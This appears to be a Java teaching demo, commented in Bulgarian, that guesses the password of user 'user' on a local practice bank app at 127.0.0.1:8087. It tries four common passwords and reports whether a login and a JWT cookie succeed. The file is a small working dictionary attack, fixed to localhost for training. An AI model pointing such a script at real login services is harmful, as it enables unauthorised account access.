import java.net.URI;
import java.net.URLEncoder;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.util.List;

/** Кратка учебна демонстрация за локалния проект „БанкЛаб — учебна банка“. */
public class PasswordGuessingDemoSimple {
    private static final String LOGIN = "http://127.0.0.1:8087/login";
    private static final List<String> CANDIDATES = List.of("password", "admin", "qwerty", "123456");

    public static void main(String[] args) throws Exception {
        if (args.length != 0) {
            System.out.println("Стартирайте без параметри; целта е фиксирана към localhost:8087.");
            return;
        }

        var client = HttpClient.newBuilder()
                .followRedirects(HttpClient.Redirect.NEVER)
                .build();
        for (String password : CANDIDATES) {
            String form = "username=user&password=" + URLEncoder.encode(password, StandardCharsets.UTF_8);
            var request = HttpRequest.newBuilder(URI.create(LOGIN))
                    .header("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8")
                    .POST(HttpRequest.BodyPublishers.ofString(form))
                    .build();
            var response = client.send(request, HttpResponse.BodyHandlers.ofString());
            String location = response.headers().firstValue("location").orElse("");

            if (response.statusCode() == 302 && location.startsWith("/accounts")) {
                boolean jwtIssued = response.headers().firstValue("set-cookie")
                        .orElse("").startsWith("BANKLAB_TOKEN=");
                System.out.println("Входът е успешен след " + (CANDIDATES.indexOf(password) + 1) + " опита.");
                System.out.println("Получена е учебна JWT cookie: " + jwtIssued);
                return;
            }
            if (response.statusCode() == 302 && location.startsWith("/login?error")) {
                System.out.println("Кандидатът е отказан.");
                Thread.sleep(300);
                continue;
            }
            System.out.println("Неочакван отговор HTTP " + response.statusCode() + "; спирам.");
            return;
        }
        System.out.println("Няма съвпадение в краткия списък от четири кандидата.");
    }
}
